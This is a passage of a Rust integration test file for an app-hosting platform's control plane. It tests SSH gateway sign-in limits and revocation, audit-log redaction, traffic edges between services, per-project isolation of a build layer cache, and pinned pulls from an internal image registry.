    assert!(trail.as_array().unwrap().iter().any(|e| e["kind"] == "audit.exec.opened" && e["data"]["actor"] == "usr_ada"), "{trail}");

    // An agent's keys offered in turn, a stranger's then hers, forty times: no failure counted.
    tokio::time::sleep(Duration::from_millis(300)).await;
    let failed = *keys.1.lock();
    for _ in 0..40 {
        let mut h = russh::client::connect(Arc::new(russh::client::Config::default()), addr, Client).await.unwrap();
        assert!(!h.authenticate_publickey(slug.clone(), PrivateKeyWithHashAlg::new(nobody.clone(), None)).await.unwrap().success());
        assert!(h.authenticate_publickey(slug.clone(), PrivateKeyWithHashAlg::new(ada.clone(), None)).await.unwrap().success());
        let _ = h.disconnect(russh::Disconnect::ByApplication, "", "en").await;
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    tokio::time::sleep(Duration::from_millis(300)).await;
    assert_eq!(*keys.1.lock(), failed, "a connection that signed in counts no failure");
    // Neither does one refused for her other connections (ten at most: `ansible -f 20`), nor one
    // whose key couldn't be looked up: neither locks her address out.
    let mut held = Vec::new();
    loop {
        let (h, ok) = connect(ada.clone(), slug.clone()).await;
        if !ok {
            break;
        }
        held.push(h);
        assert!(held.len() <= 10, "past her limit");
    }
    for h in held {
        let _ = h.disconnect(russh::Disconnect::ByApplication, "", "en").await;
    }
    keys.3.store(true, Ordering::SeqCst);
    assert!(!connect(ada.clone(), slug.clone()).await.1);
    keys.3.store(false, Ordering::SeqCst);
    tokio::time::sleep(Duration::from_millis(300)).await;
    assert_eq!(*keys.1.lock(), failed, "a refusal that wasn't a failed sign-in counts none");

    // Keys probed one by one, offered and never signed with: the seventh refused ends it.
    let mut h = russh::client::connect(Arc::new(russh::client::Config::default()), addr, Client).await.unwrap();
    let mut refused = 0;
    for n in 0..10u8 {
        match h.authenticate_publickey_with(slug.clone(), key(100 + n).public_key().clone(), None, &mut NoSign).await {
            Ok(r) if !r.success() && !h.is_closed() => refused += 1,
            _ => break,
        }
    }
    assert_eq!(refused, 6, "six refused offers, then the connection ended");
    // A security key on her account signs in when it was touched for the signature, and not when
    // it wasn't.
    let pair = russh::keys::ssh_key::private::Ed25519Keypair::from_seed(&[9; 32]);
    let sk = russh::keys::PublicKey::from(russh::keys::ssh_key::public::SkEd25519::new(pair.public, "ssh:"));
    keys.0.lock().insert(sk.fingerprint(HashAlg::Sha256).to_string(), "usr_ada".into());
    for (flags, touched) in [(0x00, false), (0x04, false), (0x01, true)] {
        let mut h = russh::client::connect(Arc::new(russh::client::Config::default()), addr, Client).await.unwrap();
        let r = h.authenticate_publickey_with(slug.clone(), sk.clone(), None, &mut SoftSk(pair.clone(), flags)).await;
        assert!(matches!(r, Ok(ref r) if r.success() == touched), "flags {flags:#04x}: {r:?}");
        if touched {
            assert_eq!(run(&h, "echo touched", None).await.2, Some(0));
        }
        let _ = h.disconnect(russh::Disconnect::ByApplication, "", "en").await;
    }

    // A key removed from her account mid-connection: the next session is refused and the
    // connection ends.
    let (h, ok) = connect(ada.clone(), slug.clone()).await;
    assert!(ok);
    assert_eq!(run(&h, "echo still hers", None).await.2, Some(0));
    keys.0.lock().remove(&fp(&ada));
    assert!(h.channel_open_session().await.is_err(), "a removed key opens nothing");
    for _ in 0..100 {
        if h.is_closed() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(h.is_closed(), "and its connection ended");
    keys.0.lock().insert(fp(&ada), "usr_ada".into());

    // A client's signal reaches the command (the fake sleep ends with 128 + SIGINT); a session
    // closed while its command runs hangs it up.
    let (h, _) = connect(ada.clone(), slug.clone()).await;
    let ch = h.channel_open_session().await.unwrap();
    ch.exec(true, "sleep 300").await.unwrap();
    let (mut rx, tx) = ch.split();
    tokio::time::sleep(Duration::from_millis(300)).await;
    tx.signal(russh::Sig::INT).await.unwrap();
    let mut code = None;
    while let Some(m) = tokio::time::timeout(Duration::from_secs(10), rx.wait()).await.expect("the session went quiet") {
        match m {
            ChannelMsg::ExitStatus { exit_status } => code = Some(exit_status),
            ChannelMsg::Close => break,
            _ => {}
        }
    }
    assert_eq!(code, Some(130));
    let hups = || w.fake.signals.lock().iter().filter(|(_, s)| *s == apps_control::runtime::ExecSignal::Hup).count();
    let ch = h.channel_open_session().await.unwrap();
    ch.exec(true, "sleep 300").await.unwrap();
    tokio::time::sleep(Duration::from_millis(300)).await;
    let before = hups();
    ch.close().await.unwrap();
    for _ in 0..100 {
        if hups() > before {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(hups(), before + 1, "the closed session's sleep was hung up");

    // Her sessions take at most 4 of the environment's 8 shell places.
    let mut held = Vec::new();
    for _ in 0..4 {
        let ch = h.channel_open_session().await.unwrap();
        ch.exec(true, "sleep 300").await.unwrap();
        held.push(ch);
    }
    tokio::time::sleep(Duration::from_millis(300)).await;
    let (_, err, code) = run(&h, "echo a fifth", None).await;
    assert!(code == Some(1) && err.contains("you have 4 sessions open"), "{err}");
    for ch in held {
        ch.close().await.unwrap();
    }

    // Ada cut off (docs/permissions.md, "Cutting a person off"): the command she has running and
    // her connections end at once. One she opens after it works (the gate let her in as she is
    // now), and ends when another node records a cut-off and this one reads it.
    let ch = h.channel_open_session().await.unwrap();
    ch.exec(true, "sleep 300").await.unwrap();
    let (mut rx, _tx) = ch.split();
    tokio::time::sleep(Duration::from_millis(300)).await;
    assert!(w.apps.cut_off("usr_ada").await.unwrap() >= 2, "her connection and her command");
    while let Some(m) = tokio::time::timeout(Duration::from_secs(10), rx.wait()).await.expect("her command ran on") {
        if matches!(m, ChannelMsg::Close) {
            break;
        }
    }
    let closed = |h: &russh::client::Handle<Client>| h.is_closed();
    for _ in 0..100 {
        if closed(&h) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(closed(&h), "her connection ended");
    tokio::time::sleep(Duration::from_millis(5)).await;
    let (h, _) = connect(ada.clone(), slug.clone()).await;
    assert_eq!(run(&h, "echo back again", None).await.2, Some(0));
    let at = code_sql::now_ms();
    w.apps.db(move |s| s.cut_off("usr_ada", at)).await.unwrap();
    w.apps.cut_offs_pass().await;
    for _ in 0..100 {
        if closed(&h) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(closed(&h), "a cut-off another node recorded ends it here too");

    // Behind a balancer: its connections start with a PROXY v2 header, or are refused, and its
    // client's address is the one every rule sees.
    let lb = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let lb_addr = lb.local_addr().unwrap();
    tokio::spawn(w.apps.clone().serve_ssh(lb, vec!["127.0.0.1/32".parse().unwrap()]));
    assert!(russh::client::connect(Arc::new(russh::client::Config::default()), lb_addr, Client).await.is_err(), "no header, no connection");
    let mut s = tokio::net::TcpStream::connect(lb_addr).await.unwrap();
    let mut header = b"\r\n\r\n\0\r\nQUIT\n\x21\x11\x00\x0c".to_vec();
    header.extend([198, 51, 100, 9, 127, 0, 0, 1, 0xd4, 0x31, 0, 22]);
    tokio::io::AsyncWriteExt::write_all(&mut s, &header).await.unwrap();
    let mut h = russh::client::connect_stream(Arc::new(russh::client::Config::default()), s, Client).await.unwrap();
    assert!(h.authenticate_publickey(slug.clone(), PrivateKeyWithHashAlg::new(ada.clone(), None)).await.unwrap().success());
    assert!(keys.2.lock().contains(&"198.51.100.9".parse().unwrap()), "the header's client was the address");
}

/// A project's audit log (Vercel's, Render's team audit logs): its own changes (drains, limits)
/// and every service's in one listing, newest first, a page at a time; a plain setting before and
/// after, a variable only by name.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_projects_audit_log_has_every_services_changes_and_its_own() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap();
    let (st, _) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"min_instances": 2}}))).await;
    assert_eq!(st, StatusCode::OK);
    let (st, _) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}/environments/production/variables"), Some(json!({"set": {"API_KEY": "sk-very-secret"}}))).await;
    assert_eq!(st, StatusCode::OK);
    let base = format!("/v1/apps/projects/{}", w.project);
    let (st, d) = call(&w.api, "POST", &format!("{base}/drains"), Some(json!({"url": "http://127.0.0.1:9/logs", "headers": {"DD-API-KEY": "k-123"}}))).await;
    assert_eq!(st, StatusCode::CREATED, "{d}");
    let (st, _) = call(&w.api, "PUT", &format!("{base}/limits"), Some(json!({"alert_usd": 50, "hard_usd": 100}))).await;
    assert_eq!(st, StatusCode::OK);

    let (st, log) = call(&w.api, "GET", &format!("{base}/activity"), None).await;
    assert_eq!(st, StatusCode::OK, "{log}");
    let entries = log.as_array().unwrap();
    let kinds: Vec<&str> = entries.iter().map(|e| e["kind"].as_str().unwrap()).collect();
    for k in ["audit.limits", "audit.drain.added", "audit.variables", "audit.settings"] {
        assert!(kinds.contains(&k), "{k} in {kinds:?}");
    }
    assert!(entries.windows(2).all(|p| p[0]["seq"].as_i64() > p[1]["seq"].as_i64()), "newest first");
    let settings = entries.iter().find(|e| e["kind"] == "audit.settings").unwrap();
    assert_eq!(settings["service"], id, "a service's entry is in its project's listing");
    assert!(settings["data"]["changes"].as_array().unwrap().contains(&json!({"key": "run.min_instances", "before": 0, "after": 2})), "{settings}");
    let limits = entries.iter().find(|e| e["kind"] == "audit.limits").unwrap();
    assert!(limits["data"]["changes"].as_array().unwrap().contains(&json!({"key": "hard_usd", "before": null, "after": 100.0})), "{limits}");
    let text = log.to_string();
    assert!(text.contains("API_KEY") && !text.contains("sk-very-secret"), "a variable by name only");
    assert!(!text.contains("k-123") && !text.contains("/logs"), "a drain's header value and URL path never");

    // Narrowed and paged: one service's, one kind's, then older than the newest.
    let (_, only) = call(&w.api, "GET", &format!("{base}/activity?action=drain"), None).await;
    assert_eq!(only.as_array().unwrap().iter().map(|e| e["kind"].as_str().unwrap()).collect::<Vec<_>>(), ["audit.drain.added"]);
    let (_, mine) = call(&w.api, "GET", &format!("{base}/activity?service={id}"), None).await;
    assert!(mine.as_array().unwrap().iter().all(|e| e["service"] == id) && !mine.as_array().unwrap().is_empty(), "{mine}");
    let (_, page) = call(&w.api, "GET", &format!("{base}/activity?limit=1"), None).await;
    let newest = page[0]["seq"].as_i64().unwrap();
    let (_, next) = call(&w.api, "GET", &format!("{base}/activity?limit=1&before={newest}"), None).await;
    assert_eq!(next[0]["seq"], entries[1]["seq"]);
    assert_eq!(call(&w.api, "GET", &format!("{base}/activity?action=Drain%25"), None).await.0, StatusCode::BAD_REQUEST);
    // Another project's listing has none of it.
    let (_, other) = call(&w.api, "GET", "/v1/apps/projects/elsewhere/activity", None).await;
    assert_eq!(other, json!([]));
}

/// Traffic between services (Railway's network flows): what an instance's network counted from
/// each peer address becomes an edge from the service at that address to the instance's, only
/// what grew between reads, by minute; an address of another project's service (which its
/// private network can't carry) or of anything else never becomes one.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn calls_between_a_projects_services_are_edges_of_its_traffic() {
    use apps_control::runtime::flows::PeerFlow;
    let w = world().await;
    let (api, _) = image_service(&w, "api", json!({"port": 80, "min_instances": 1})).await;
    let (web, _) = image_service(&w, "web", json!({"port": 80})).await;
    let (api, web) = (api["id"].as_str().unwrap().to_string(), web["id"].as_str().unwrap().to_string());
    let other = w.ws.create("", "elsewhere", "", None).unwrap().id;
    let (st, spy) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": other, "name": "spy", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{spy}");
    let spy = spy["id"].as_str().unwrap().to_string();
    let mut name = None;
    for _ in 0..200 {
        name = w.fake.instances(&api).into_iter().find(|(_, _, st)| *st == FakeState::Running).map(|(n, _, _)| n);
        if name.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let name = name.expect("api runs");
    let net = w.fake.spec(&name).unwrap().network.expect("on the project's network");
    let (web_ip, spy_ip, host_ip) = ("10.252.0.5".parse().unwrap(), "10.252.0.6".parse().unwrap(), "10.252.0.1".parse().unwrap());
    w.fake.set_address(&net, web_ip, &web, "production");
    w.fake.set_address(&net, spy_ip, &spy, "production");
    let flow = |peer, conns, bytes_in, bytes_out, resets| PeerFlow { peer, conns, bytes_in, bytes_out, resets };
    w.fake.set_flows(&name, vec![flow(web_ip, 3, 1200, 5400, 0), flow(spy_ip, 9, 900, 900, 9), flow(host_ip, 7, 700, 700, 0)]);
    w.apps.sample_flows().await;
    w.fake.set_flows(&name, vec![flow(web_ip, 5, 2000, 9000, 1), flow(spy_ip, 12, 1200, 1200, 9), flow(host_ip, 8, 800, 800, 0)]);
    w.apps.sample_flows().await;
    w.apps.flush_meters(true).await;
    let (st, t) = call(&w.api, "GET", &format!("/v1/apps/projects/{}/traffic", w.project), None).await;
    assert_eq!((st, &t["counted"]), (StatusCode::OK, &json!(true)), "{t}");
    assert_eq!(t["edges"], json!([{ "from": web, "to": api, "environment": "production", "conns": 5, "bytes_in": 2000, "bytes_out": 9000, "resets": 1 }]), "{t}");
    let (_, theirs) = call(&w.api, "GET", &format!("/v1/apps/projects/{other}/traffic"), None).await;
    assert_eq!(theirs["edges"], json!([]), "{theirs}");
}

/// A build's session for its project's layer cache (`layer_cache`) reads and writes that
/// project's prefix and nothing else in the bucket: another project's layers are AccessDenied,
/// read, written or listed, and so is a prefix that only starts like its own. A layer that isn't
/// there is a 404 (BuildKit takes a 403 for an error). Emptying one project leaves the other's.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_layer_caches_session_reaches_only_its_own_projects_prefix() {
    use apps_control::layer_cache::LayerCache;
    use aws_sdk_s3::error::ProvideErrorMetadata;
    let st = storage::start().await;
    let cache = LayerCache::new(st.control(), st.s3.clone());
    let (a, b) = (cache.grant("prj_a", Duration::from_secs(600)).await.unwrap(), cache.grant("prj_b", Duration::from_secs(600)).await.unwrap());
    assert_eq!((a.bucket.as_str(), a.prefix.as_str(), a.endpoint.as_str()), (apps_control::layer_cache::BUCKET, "prj_a/", st.s3.as_str()));
    assert!(!format!("{a:?}").contains(&a.secret_access_key) && !format!("{a:?}").contains(&a.session_token), "{a:?}");
    let client = |g: &apps_control::layer_cache::Grant| {
        let creds = aws_sdk_s3::config::Credentials::new(&g.access_key_id, &g.secret_access_key, Some(g.session_token.clone()), None, "test");
        let conf = aws_sdk_s3::Config::builder().behavior_version(aws_sdk_s3::config::BehaviorVersion::latest()).region(aws_sdk_s3::config::Region::new(g.region.clone())).endpoint_url(&g.endpoint).credentials_provider(creds).force_path_style(true).build();
        aws_sdk_s3::Client::from_conf(conf)
    };
    let (ca, cb) = (client(&a), client(&b));
    let bucket = apps_control::layer_cache::BUCKET;
    let code = |e: &dyn ProvideErrorMetadata| e.code().unwrap_or("?").to_string();
    let put = |c: &aws_sdk_s3::Client, k: &str| {
        let f = c.put_object().bucket(bucket).key(k).body(aws_sdk_s3::primitives::ByteStream::from_static(b"layer")).send();
        async move { f.await.map(drop).map_err(|e| code(&e)) }
    };
    let get = |c: &aws_sdk_s3::Client, k: &str| {
        let f = c.get_object().bucket(bucket).key(k).send();
        async move { f.await.map(drop).map_err(|e| code(&e)) }
    };
    let list = |c: &aws_sdk_s3::Client, p: &str| {
        let f = c.list_objects_v2().bucket(bucket).prefix(p).send();
        async move { f.await.map(|o| o.contents().len()).map_err(|e| code(&e)) }
    };
    put(&ca, "prj_a/blobs/sha256:1").await.unwrap();
    put(&cb, "prj_b/manifests/svc_b").await.unwrap();
    get(&ca, "prj_a/blobs/sha256:1").await.unwrap();
    assert_eq!(list(&ca, "prj_a/").await, Ok(1));
    let missing = ca.head_object().bucket(bucket).key("prj_a/blobs/sha256:none").send().await.unwrap_err();
    assert_eq!(missing.raw_response().map(|r| r.status().as_u16()), Some(404));
    for (what, denied) in [
        ("read", get(&ca, "prj_b/manifests/svc_b").await.map(|_| 0)),
        ("written", put(&ca, "prj_b/manifests/svc_b").await.map(|_| 0)),
        ("listed", list(&ca, "prj_b/").await),
        ("listed whole", list(&ca, "").await),
        ("a prefix that starts alike", put(&ca, "prj_ab/blobs/x").await.map(|_| 0)),
        ("outside every prefix", put(&ca, "loose").await.map(|_| 0)),
    ] {
        assert_eq!(denied, Err("AccessDenied".to_string()), "{what}");
    }
    cache.purge("prj_a").await.unwrap();
    assert!(cache.objects("prj_a").await.unwrap().0.is_empty());
    assert_eq!(cache.objects("prj_b").await.unwrap().0.iter().map(|o| o.key.as_str()).collect::<Vec<_>>(), ["prj_b/manifests/svc_b"]);
    assert_eq!(cache.projects().await.unwrap(), ["prj_b"]);
}

/// With the layer cache on (`layer_cache`), an open environment's build reads and writes its
/// project's layers (a preview only its own manifest); a closed one's (a fork's) gets none.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_closed_build_never_gets_the_layer_cache() {
    let w = world().await;
    let st = storage::start().await;
    w.apps.set_layer_cache(apps_control::layer_cache::LayerCache::new(st.control(), st.s3.clone()));
    let (st_, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st_, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let prefix = format!("{}/", w.project);
    assert_eq!(w.fake.build_layers.lock().last().cloned().flatten(), Some((prefix, vec![format!("{id}.production"), id.clone()])));
    let env = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"egress": {"mode": "roll"}}))).await.0, StatusCode::OK);
    // Built again (not the same inputs' image reused), on its project's closed network.
    let (st_, d) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({"closed": true, "no_cache": true}))).await;
    assert_eq!(st_, StatusCode::ACCEPTED, "{d}");
    settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert_eq!(w.fake.build_networks.lock().last().cloned().flatten(), Some(format!("roll-apps-build-{}", w.project.strip_prefix("prj_").unwrap_or(&w.project))));
    assert_eq!(w.fake.build_layers.lock().last().cloned(), Some(None), "a closed build reads and writes no layers of the project's");
}

/// roll packages as roll apps' registry: images there resolve in process, by digest.
#[derive(Default)]
struct FakePackages {
    tags: Mutex<BTreeMap<String, String>>,
    asked: Mutex<Vec<(String, String)>>,
}

#[async_trait]
impl apps_control::integrations::Packages for FakePackages {
    fn host(&self) -> &str {
        "127.0.0.1:7171"
    }

    async fn pull(&self, project: &str, service: &str, image: &str) -> anyhow::Result<Option<apps_control::integrations::Pull>> {
        self.asked.lock().push((project.to_string(), service.to_string()));
        let (name, digest) = match image.split_once('@') {
            Some((name, digest)) => (name, Some(digest.to_string())),
            None => {
                let (name, tag) = image.rsplit_once(':').filter(|(_, t)| !t.contains('/')).unwrap_or((image, "latest"));
                (name, self.tags.lock().get(tag).cloned())
            }
        };
        let Some(digest) = digest else { anyhow::bail!("{image} isn't in roll's registry") };
        Ok(Some(apps_control::integrations::Pull { pinned: format!("{name}@{digest}"), login: Some(apps_control::runtime::RegistryLogin { server: self.host().into(), username: "roll-apps".into(), password: "rlpk_minted".into() }) }))
    }
}

/// An image in roll's own registry (roll packages; docs/packages/README.md, "roll apps"): its
/// address isn't refused as a private host, it's pinned in process and pulled with the login
/// minted for the service, and a moved tag deploys the environments following it at once.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_image_in_rolls_registry_pulls_pinned_with_a_minted_login() {
    let w = world().await;
    let reg = Arc::new(FakePackages::default());
    let (d1, d2) = (format!("sha256:{}", "a".repeat(64)), format!("sha256:{}", "b".repeat(64)));
    reg.tags.lock().insert("v1".into(), d1.clone());
    w.apps.set_packages(reg.clone());
    let image = "127.0.0.1:7171/acme/web:v1";
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "web", "source": {"kind": "image", "image": image}, "run": {"port": 80} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let sid = svc["id"].as_str().unwrap().to_string();
    let d = settled(&w, &sid, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!((d["status"].as_str(), d["image"].as_str()), (Some("active"), Some(format!("127.0.0.1:7171/acme/web@{d1}").as_str())), "{d}");
    assert_eq!(w.fake.pulled_as.lock().as_deref(), Some("roll-apps"));
    assert_eq!(reg.asked.lock().last().cloned(), Some((w.project.clone(), sid.clone())));
    // Following the tag: a push that moves it deploys now, not at the next watch pass.
    let env = format!("/v1/apps/services/{sid}/environments/production");
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"follow_tag": true}))).await.1["follow_tag"], true);
    reg.tags.lock().insert("v1".into(), d2.clone());
    assert!(w.apps.roll_tag_moved("127.0.0.1:7171/acme/other").await.is_empty(), "another package's tag");
    let started = w.apps.roll_tag_moved("127.0.0.1:7171/acme/web").await;
    assert_eq!(started.len(), 1, "one deploy for the move");
    let d = settled(&w, &sid, "production", &started[0]).await;
    assert_eq!((d["status"].as_str(), d["image"].as_str()), (Some("active"), Some(format!("127.0.0.1:7171/acme/web@{d2}").as_str())), "{d}");
    // An image roll's registry won't give the service fails its deploy, saying why.
    let (_, svc) = call(&w.api, "PATCH", &format!("/v1/apps/services/{sid}"), Some(json!({"source": {"kind": "image", "image": "127.0.0.1:7171/acme/web:gone"}}))).await;
    assert_eq!(svc["source"]["image"], "127.0.0.1:7171/acme/web:gone", "{svc}");
    let (_, d) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({}))).await;
    let d = settled(&w, &sid, "production", d["id"].as_str().unwrap()).await;
    assert_eq!(d["status"], "failed", "{d}");
}
